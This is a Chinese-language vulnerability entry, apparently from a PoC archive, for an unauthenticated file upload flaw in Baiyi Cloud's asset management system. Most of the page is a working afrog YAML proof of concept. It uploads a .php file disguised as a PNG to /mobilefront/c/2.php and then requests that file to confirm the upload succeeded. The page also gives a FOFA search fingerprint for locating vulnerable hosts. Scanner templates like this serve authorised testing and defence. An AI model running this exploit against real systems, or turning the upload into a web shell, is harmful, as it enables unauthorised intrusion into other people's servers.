---
title: 'baiyi-mobilefront2-fileupload: 百易云资产管理运营系统mobilefront2前台文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 百易
product: 百易云资产管理运营系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/baiyi-mobilefront2-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/poU_T14V0ufElXqPnKEdbFqEcwBS1vuqjk7vjcPku6bbj_jKEK49Hw6yW4xIiLRdE0RWPN_ptE9UCTVyZ0ltpXFRQtxFrU8AZ4L7eBYeQW6CBxjPexb78EBtcD2BTPXq36U9dXREYN84MdV_DR09a5cwHdUat18
references:
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E8%B5%84%E7%AE%A1%E4%BA%91/%E8%B5%84%E4%BA%A7%E7%AE%A1%E7%90%86%E8%BF%90%E8%90%A5%E7%B3%BB%E7%BB%9Fmobilefront2%E5%89%8D%E5%8F%B0%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
---

# baiyi-mobilefront2-fileupload: 百易云资产管理运营系统mobilefront2前台文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/poU_T14V0ufElXqPnKEdbFqEcwBS1vuqjk7vjcPku6bbj_jKEK49Hw6yW4xIiLRdE0RWPN_ptE9UCTVyZ0ltpXFRQtxFrU8AZ4L7eBYeQW6CBxjPexb78EBtcD2BTPXq36U9dXREYN84MdV_DR09a5cwHdUat18) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：百易云资产管理运营系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

湖南众合百易信息技术有限公司（简称：百易云）成立于2017年是一家专注于不动产领域数字化研发及服务的国家高新技术企业，公司拥有不动产领域的数字化全面解决方案、覆盖住宅、写字楼、商业中心、专业市场、产业园区、公建、后勤等多种业态、通过数字化帮助企业实现数字化转型，有效提高公司管理水平及业务办理效率、降低运营成本，公司自成立以来，已帮助众多企业实现数字化转型。资产管理运营系统mobilefront2前台文件上传漏洞fofa: body="media/css/uniform.default.css" && body="资管云"

## PoC

```yaml
id: baiyi-mobilefront2-fileupload

info:
  name: 百易云资产管理运营系统mobilefront2前台文件上传漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    湖南众合百易信息技术有限公司（简称：百易云）成立于2017年是一家专注于不动产领域数字化研发及服务的国家高新技术企业，公司拥有不动产领域的数字化全面解决方案、覆盖住宅、写字楼、商业中心、专业市场、产业园区、公建、后勤等多种业态、通过数字化帮助企业实现数字化转型，有效提高公司管理水平及业务办理效率、降低运营成本，公司自成立以来，已帮助众多企业实现数字化转型。资产管理运营系统mobilefront2前台文件上传漏洞
    fofa: body="media/css/uniform.default.css" && body="资管云"
  tags: baiyi,fileupload
  created: 2024/12/06

set:
  rboundary: randomLowercase(8)
  filename: randomLowercase(10)
  rbody: randomLowercase(32)
rules:
  r0:
    request:
      method: POST
      path: /mobilefront/c/2.php
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file1\"; filename=\"{{filename}}.php\"\r\n\
        Content-Type: image/png\r\n\
        \r\n\
        {{rbody}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b'"src":') && response.body.bcontains(b'"size":') && response.body.bcontains(b'"error":')
    output:
      search: '"/c\\\\/images2\\\\/(?P<file>.+?).php\"".bsubmatch(response.body)'
      file: search["file"]
  r1:
    request:
      method: GET
      path: /mobilefront/c/images2/{{file}}.php
    expression: response.status == 200 && response.body.bcontains(bytes(rbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_baiyi-mobilefront2-fileupload-百易云资产管理运营系统mobilefront2前台文件上传漏洞.yaml`](../../pocs/2025/2025_baiyi-mobilefront2-fileupload-百易云资产管理运营系统mobilefront2前台文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/baiyi-mobilefront2-fileupload.yaml
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E8%B5%84%E7%AE%A1%E4%BA%91/%E8%B5%84%E4%BA%A7%E7%AE%A1%E7%90%86%E8%BF%90%E8%90%A5%E7%B3%BB%E7%BB%9Fmobilefront2%E5%89%8D%E5%8F%B0%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
